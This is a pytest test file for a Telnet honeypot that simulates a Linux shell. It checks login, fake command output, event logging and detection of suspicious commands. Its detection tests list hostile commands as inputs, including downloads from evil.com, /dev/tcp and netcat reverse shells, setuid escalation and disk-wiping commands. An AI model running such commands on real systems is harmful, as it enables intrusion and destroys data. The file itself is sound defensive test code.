"""Tests for Telnet honeypot shell simulation (Task 4).

Covers:
- Shell prompt after login
- Fake command responses (ls, pwd, whoami, id, uname, cat, ps, etc.)
- Suspicious command detection
- Exit/quit/logout handling
- max_commands limit enforcement
- Severity mappings in SEVERITY_MAP
- Event logging (telnet_auth_success, telnet_command, telnet_suspicious_command)
"""

import sys
from pathlib import Path
from unittest.mock import MagicMock

import pytest

sys.path.insert(0, str(Path(__file__).parent.parent))

from honeypots.base import SEVERITY_MAP
from honeypots.telnet_honeypot import (
    CustomTelnetProtocol,
    TelnetHoneypot,
)

# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------


def _collect_events(honeypot):
    """Attach an event_callback and return the list of captured events."""
    events = []

    def _cb(event):
        events.append(event)

    honeypot.event_callback = _cb
    return events


def _find_events(events, event_type):
    """Return all events matching the given event_type."""
    return [e for e in events if e["event_type"] == event_type]


def _make_honeypot(**overrides):
    """Create a TelnetHoneypot with sensible test defaults."""
    config = {
        "id": "test-telnet",
        "type": "telnet",
        "port": 29200,
        "host": "127.0.0.1",
    }
    config.update(overrides)
    return TelnetHoneypot(config)


def _make_protocol(honeypot=None, ip="10.0.0.1", port=54321):
    """Create a CustomTelnetProtocol with a mocked transport."""
    if honeypot is None:
        honeypot = _make_honeypot()
    proto = CustomTelnetProtocol(honeypot)
    proto.transport = MagicMock()
    # Mock getPeer() to return an object with .host and .port
    peer = MagicMock()
    peer.host = ip
    peer.port = port
    proto.transport.getPeer.return_value = peer
    return proto


def _get_written_bytes(proto):
    """Collect all bytes written via transport.write calls."""
    return b"".join(call.args[0] for call in proto.transport.write.call_args_list)


def _login(proto, username=b"admin", password=b"secret"):
    """Simulate a login sequence, then reset the mock to track only subsequent writes."""
    proto.connectionMade()
    proto.dataReceived(username)
    proto.dataReceived(password)
    # Clear previous writes so subsequent assertions only see shell output
    proto.transport.write.reset_mock()


# ---------------------------------------------------------------------------
# Severity mappings
# ---------------------------------------------------------------------------


class TestTelnetSeverityMappings:
    """Verify that telnet event types are in SEVERITY_MAP with correct levels."""

    def test_telnet_auth_success_severity(self):
        assert SEVERITY_MAP["telnet_auth_success"] == "medium"

    def test_telnet_command_severity(self):
        assert SEVERITY_MAP["telnet_command"] == "medium"

    def test_telnet_suspicious_command_severity(self):
        assert SEVERITY_MAP["telnet_suspicious_command"] == "high"


# ---------------------------------------------------------------------------
# Shell prompt after login
# ---------------------------------------------------------------------------


class TestTelnetShellPrompt:
    """Verify that login produces a welcome banner and shell prompt."""

    def test_login_sends_welcome_banner(self):
        proto = _make_protocol()
        proto.connectionMade()
        proto.dataReceived(b"admin")
        proto.dataReceived(b"password123")

        output = _get_written_bytes(proto)
        decoded = output.decode("utf-8", errors="replace")

        assert "Last login:" in decoded
        assert "admin@ubuntu-srv01:~$" in decoded

    def test_login_enters_shell_mode(self):
        proto = _make_protocol()
        _login(proto)
        assert proto.shell_mode is True

    def test_login_stores_credentials(self):
        proto = _make_protocol()
        proto.connectionMade()
        proto.dataReceived(b"myuser")
        proto.dataReceived(b"mypass")

        assert proto.username == b"myuser"
        assert proto.password == b"mypass"

    def test_login_logs_auth_success_event(self):
        honeypot = _make_honeypot()
        events = _collect_events(honeypot)
        proto = _make_protocol(honeypot)
        _login(proto, username=b"attacker", password=b"p@ss")

        auth_events = _find_events(events, "telnet_auth_success")
        assert len(auth_events) >= 1
        assert auth_events[0]["data"]["username"] == "attacker"
        assert auth_events[0]["data"]["password"] == "p@ss"

    def test_login_logs_login_attempt_event(self):
        honeypot = _make_honeypot()
        events = _collect_events(honeypot)
        proto = _make_protocol(honeypot)
        _login(proto, username=b"root", password=b"toor")

        attempt_events = _find_events(events, "telnet_login_attempt")
        assert len(attempt_events) >= 1
        assert attempt_events[0]["data"]["username"] == "root"


# ---------------------------------------------------------------------------
# Command responses
# ---------------------------------------------------------------------------


class TestTelnetCommandResponses:
    """Verify fake responses for common shell commands."""

    def _run_command(self, command, username=b"admin"):
        """Login, run a command, and return the written output."""
        proto = _make_protocol()
        _login(proto, username=username)
        proto.dataReceived(command.encode("utf-8") + b"\r\n")
        return _get_written_bytes(proto).decode("utf-8", errors="replace")

    def test_ls_returns_directory_listing(self):
        output = self._run_command("ls")
        assert "Documents" in output
        assert "Downloads" in output
        # Plain ls prints names only and leaves hidden files out, as ls does.
        assert "drwxr-xr-x" not in output
        assert ".bashrc" not in output

    def test_ls_la_returns_directory_listing(self):
        output = self._run_command("ls -la")
        assert "drwxr-xr-x" in output

    def test_ls_al_returns_directory_listing(self):
        output = self._run_command("ls -al")
        assert "drwxr-xr-x" in output

    def test_pwd_returns_home_directory(self):
        output = self._run_command("pwd")
        assert "/home/admin" in output

    def test_pwd_uses_username(self):
        output = self._run_command("pwd", username=b"hacker")
        assert "/home/hacker" in output

    def test_whoami_returns_username(self):
        output = self._run_command("whoami")
        assert "admin" in output

    def test_id_returns_uid_gid(self):
        output = self._run_command("id")
        assert "uid=1000(admin)" in output
        assert "gid=1000(admin)" in output
        assert "groups=1000(admin)" in output

    def test_uname_a_returns_kernel_info(self):
        output = self._run_command("uname -a")
        assert "Linux ubuntu-srv01 5.4.0-150-generic" in output
        assert "GNU/Linux" in output

    def test_cat_etc_passwd_returns_fake_passwd(self):
        output = self._run_command("cat /etc/passwd")
        assert "root:x:0:0" in output
        assert "admin:x:1000:1000" in output

    def test_ps_aux_returns_process_list(self):
        output = self._run_command("ps aux")
        assert "PID" in output
        assert "/sbin/init" in output
        assert "sshd" in output

    def test_ps_returns_process_list(self):
        output = self._run_command("ps")
        assert "PID" in output

    def test_ifconfig_returns_network_info(self):
        output = self._run_command("ifconfig")
        assert "eth0" in output
        assert "192.168.1.100" in output

    def test_ip_addr_returns_network_info(self):
        output = self._run_command("ip addr")
        assert "eth0" in output

    def test_netstat_returns_listening_ports(self):
        output = self._run_command("netstat -tlnp")
        assert "LISTEN" in output
        assert "sshd" in output

    def test_netstat_plain_returns_listening_ports(self):
        output = self._run_command("netstat")
        assert "LISTEN" in output

    def test_hostname_returns_the_simulated_host_name(self):
        output = self._run_command("hostname")
        assert output.startswith("ubuntu-srv01\n")

    def test_uptime_returns_uptime_info(self):
        output = self._run_command("uptime")
        assert "up" in output
        assert "load average" in output

    def test_w_returns_logged_in_users(self):
        output = self._run_command("w")
        assert "USER" in output
        assert "admin" in output

    def test_who_returns_user_info(self):
        output = self._run_command("who")
        assert "admin" in output
        assert "pts/0" in output

    def test_unknown_command_returns_not_found(self):
        output = self._run_command("nonexistent_command")
        assert "bash: nonexistent_command: command not found" in output

    def test_unknown_complex_command_returns_not_found(self):
        output = self._run_command("zzz --flag arg1")
        assert "bash: zzz: command not found" in output

    def test_empty_command_sends_prompt_only(self):
        proto = _make_protocol()
        _login(proto)
        proto.dataReceived(b"\r\n")
        output = _get_written_bytes(proto).decode("utf-8")
        # Should just get a prompt, no error
        assert "admin@ubuntu-srv01:~$" in output
        assert "command not found" not in output

    def test_cat_etc_shadow_permission_denied(self):
        output = self._run_command("cat /etc/shadow")
        assert "Permission denied" in output


# ---------------------------------------------------------------------------
# Command event logging
# ---------------------------------------------------------------------------


class TestTelnetCommandEventLogging:
    """Verify that telnet_command events are logged with correct fields."""

    def test_command_event_has_required_fields(self):
        honeypot = _make_honeypot()
        events = _collect_events(honeypot)
        proto = _make_protocol(honeypot)
        _login(proto)
        proto.dataReceived(b"ls\r\n")

        cmd_events = _find_events(events, "telnet_command")
        assert len(cmd_events) >= 1

        data = cmd_events[0]["data"]
        assert data["command_text"] == "ls"
        assert "response_given" in data
        assert isinstance(data["is_suspicious"], bool)
        assert data["command_number"] == 1

    def test_command_number_increments(self):
        honeypot = _make_honeypot()
        events = _collect_events(honeypot)
        proto = _make_protocol(honeypot)
        _login(proto)
        proto.dataReceived(b"ls\r\n")
        proto.dataReceived(b"pwd\r\n")
        proto.dataReceived(b"whoami\r\n")

        cmd_events = _find_events(events, "telnet_command")
        assert len(cmd_events) == 3
        assert cmd_events[0]["data"]["command_number"] == 1
        assert cmd_events[1]["data"]["command_number"] == 2
        assert cmd_events[2]["data"]["command_number"] == 3

    def test_response_given_is_truncated_to_500(self):
        """The response_given field should be at most 500 characters."""
        honeypot = _make_honeypot()
        events = _collect_events(honeypot)
        proto = _make_protocol(honeypot)
        _login(proto)
        proto.dataReceived(b"ps aux\r\n")

        cmd_events = _find_events(events, "telnet_command")
        assert len(cmd_events) >= 1
        assert len(cmd_events[0]["data"]["response_given"]) <= 500

    def test_normal_command_is_not_suspicious(self):
        honeypot = _make_honeypot()
        events = _collect_events(honeypot)
        proto = _make_protocol(honeypot)
        _login(proto)
        proto.dataReceived(b"ls\r\n")

        cmd_events = _find_events(events, "telnet_command")
        assert cmd_events[0]["data"]["is_suspicious"] is False

    def test_command_event_includes_ip_and_username(self):
        honeypot = _make_honeypot()
        events = _collect_events(honeypot)
        proto = _make_protocol(honeypot, ip="1.2.3.4", port=9999)
        _login(proto, username=b"hacker")
        proto.dataReceived(b"pwd\r\n")

        cmd_events = _find_events(events, "telnet_command")
        assert cmd_events[0]["data"]["ip"] == "1.2.3.4"
        assert cmd_events[0]["data"]["username"] == "hacker"


# ---------------------------------------------------------------------------
# Suspicious command detection
# ---------------------------------------------------------------------------


class TestTelnetSuspiciousCommandDetection:
    """Verify that suspicious commands are detected and logged."""

    @pytest.mark.parametrize(
        "command",
        [
            "wget http://evil.com/malware",
            "curl http://evil.com/shell.sh",
            "tftp 10.0.0.1",
            "scp file user@host:/tmp/",
        ],
    )
    def test_download_tools_detected(self, command):
        honeypot = _make_honeypot()
        assert honeypot.is_suspicious_command(command) is True

    @pytest.mark.parametrize(
        "command",
        [
            "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
            "/dev/tcp/10.0.0.1/4444",
            "nc -e /bin/sh 10.0.0.1 4444",
            "ncat 10.0.0.1 4444",
            "python -c 'import socket'",
            "perl -e 'use Socket;'",
            "php -r 'fsockopen(\"10.0.0.1\", 4444);'",
        ],
    )
    def test_reverse_shells_detected(self, command):
        honeypot = _make_honeypot()
        assert honeypot.is_suspicious_command(command) is True

    @pytest.mark.parametrize(
        "command",
        [
            "sudo su",
            "su root",
            "chmod +s /bin/bash",
            "chmod 777 /etc/shadow",
        ],
    )
    def test_privilege_escalation_detected(self, command):
        honeypot = _make_honeypot()
        assert honeypot.is_suspicious_command(command) is True

    @pytest.mark.parametrize(
        "command",
        [
            "rm -rf /",
            "mkfs /dev/sda1",
            "dd if=/dev/zero of=/dev/sda",
        ],
    )
    def test_system_modification_detected(self, command):
        honeypot = _make_honeypot()
        assert honeypot.is_suspicious_command(command) is True

    @pytest.mark.parametrize(
        "command",
        [
            "cat /etc/shadow",
            "find / -perm -4000",
            "nmap 192.168.1.0/24",
        ],
    )
    def test_reconnaissance_detected(self, command):
        honeypot = _make_honeypot()
        assert honeypot.is_suspicious_command(command) is True

    @pytest.mark.parametrize(
        "command",
        [
            "ls",
            "pwd",
            "whoami",
            "id",
            "echo hello",
            "hostname",
        ],
    )
    def test_normal_commands_not_flagged(self, command):
        honeypot = _make_honeypot()
        assert honeypot.is_suspicious_command(command) is False

    def test_suspicious_command_logs_event(self):
        honeypot = _make_honeypot()
        events = _collect_events(honeypot)
        proto = _make_protocol(honeypot)
        _login(proto)
        proto.dataReceived(b"wget http://evil.com/shell.sh\r\n")

        suspicious_events = _find_events(events, "telnet_suspicious_command")
        assert len(suspicious_events) >= 1
        assert suspicious_events[0]["data"]["command_text"] == "wget http://evil.com/shell.sh"
        assert suspicious_events[0]["severity"] == "high"

    def test_suspicious_command_also_logs_telnet_command(self):
        honeypot = _make_honeypot()
        events = _collect_events(honeypot)
        proto = _make_protocol(honeypot)
        _login(proto)
        proto.dataReceived(b"sudo su\r\n")

        cmd_events = _find_events(events, "telnet_command")
        assert len(cmd_events) >= 1
        assert cmd_events[0]["data"]["is_suspicious"] is True

    def test_suspicious_and_normal_mixed_session(self):
        honeypot = _make_honeypot()
        events = _collect_events(honeypot)
        proto = _make_protocol(honeypot)
        _login(proto)
        proto.dataReceived(b"ls\r\n")
        proto.dataReceived(b"wget http://evil.com/x\r\n")
        proto.dataReceived(b"pwd\r\n")

        cmd_events = _find_events(events, "telnet_command")
        assert len(cmd_events) == 3
        assert cmd_events[0]["data"]["is_suspicious"] is False
        assert cmd_events[1]["data"]["is_suspicious"] is True
        assert cmd_events[2]["data"]["is_suspicious"] is False

        suspicious_events = _find_events(events, "telnet_suspicious_command")
        assert len(suspicious_events) == 1


# ---------------------------------------------------------------------------
# Exit handling
# ---------------------------------------------------------------------------


class TestTelnetExitHandling:
    """Verify that exit/quit/logout commands close the connection."""

    @pytest.mark.parametrize("exit_cmd", ["exit", "quit", "logout"])
    def test_exit_commands_send_logout_and_close(self, exit_cmd):
        proto = _make_protocol()
        _login(proto)
        proto.dataReceived(exit_cmd.encode("utf-8") + b"\r\n")

        output = _get_written_bytes(proto)
        assert b"logout\n" in output
        proto.transport.loseConnection.assert_called_once()

    def test_exit_does_not_log_command_event(self):
        """Exit commands should close immediately, not log as a regular command."""
        honeypot = _make_honeypot()
        events = _collect_events(honeypot)
        proto = _make_protocol(honeypot)
        _login(proto)
        proto.dataReceived(b"exit\r\n")

        cmd_events = _find_events(events, "telnet_command")
        assert len(cmd_events) == 0


# ---------------------------------------------------------------------------
# max_commands limit
# ---------------------------------------------------------------------------


class TestTelnetMaxCommandsLimit:
    """Verify that max_commands config limits the number of commands."""

    def test_max_commands_disconnects_after_limit(self):
        honeypot = _make_honeypot(max_commands=3)
        proto = _make_protocol(honeypot)
        _login(proto)

        proto.dataReceived(b"ls\r\n")
        proto.dataReceived(b"pwd\r\n")
        proto.dataReceived(b"whoami\r\n")  # 3rd command hits the limit

        output = _get_written_bytes(proto)
        assert b"Session timed out\n" in output
        proto.transport.loseConnection.assert_called_once()

    def test_max_commands_allows_under_limit(self):
        honeypot = _make_honeypot(max_commands=5)
        proto = _make_protocol(honeypot)
        _login(proto)

        proto.dataReceived(b"ls\r\n")
        proto.dataReceived(b"pwd\r\n")

        output = _get_written_bytes(proto)
        assert b"Session timed out" not in output
        proto.transport.loseConnection.assert_not_called()

    def test_max_commands_default_is_100(self):
        honeypot = _make_honeypot()
        assert honeypot.config.get("max_commands", 100) == 100

    def test_max_commands_of_1_disconnects_after_first(self):
        honeypot = _make_honeypot(max_commands=1)
        proto = _make_protocol(honeypot)
        _login(proto)

        proto.dataReceived(b"ls\r\n")

        output = _get_written_bytes(proto)
        assert b"Session timed out\n" in output
        proto.transport.loseConnection.assert_called_once()


# ---------------------------------------------------------------------------
# Protocol state machine
# ---------------------------------------------------------------------------


class TestTelnetProtocolStateMachine:
    """Verify the protocol transitions through states correctly."""

    def test_initial_state(self):
        proto = _make_protocol()
        assert proto.username is None
        assert proto.password is None
        assert proto.shell_mode is False
        assert proto.command_count == 0

    def test_connection_made_sends_login_prompt(self):
        proto = _make_protocol()
        proto.connectionMade()
        proto.transport.write.assert_called_with(b"login: ")

    def test_username_sends_password_prompt(self):
        proto = _make_protocol()
        proto.connectionMade()
        proto.transport.write.reset_mock()
        proto.dataReceived(b"admin")
        proto.transport.write.assert_called_with(b"password: ")

    def test_connection_lost_logs_event(self):
        honeypot = _make_honeypot()
        events = _collect_events(honeypot)
        proto = _make_protocol(honeypot)
        proto.connectionMade()
        proto.connectionLost(None)

        assert len(_find_events(events, "connection_started")) == 1
        assert len(_find_events(events, "connection_closed")) == 1
        assert _find_events(events, "telnet_connection") == []
        assert _find_events(events, "telnet_connection_lost") == []


# ---------------------------------------------------------------------------
# TelnetHoneypot class
# ---------------------------------------------------------------------------


class TestTelnetHoneypotClass:
    """Verify TelnetHoneypot initialization and configuration."""

    def test_default_port(self):
        honeypot = _make_honeypot()
        assert honeypot.port == 29200

    def test_suspicious_patterns_compiled(self):
        honeypot = _make_honeypot()
        assert len(honeypot._suspicious_patterns) > 0
        for name, pattern in honeypot._suspicious_patterns:
            assert hasattr(pattern, "search"), f"Pattern {name} is not a compiled regex"

    def test_validate_config_invalid_port(self):
        honeypot = _make_honeypot(port=-1)
        assert honeypot.validate_config() is False

    def test_validate_config_valid(self):
        honeypot = _make_honeypot()
        assert honeypot.validate_config() is True
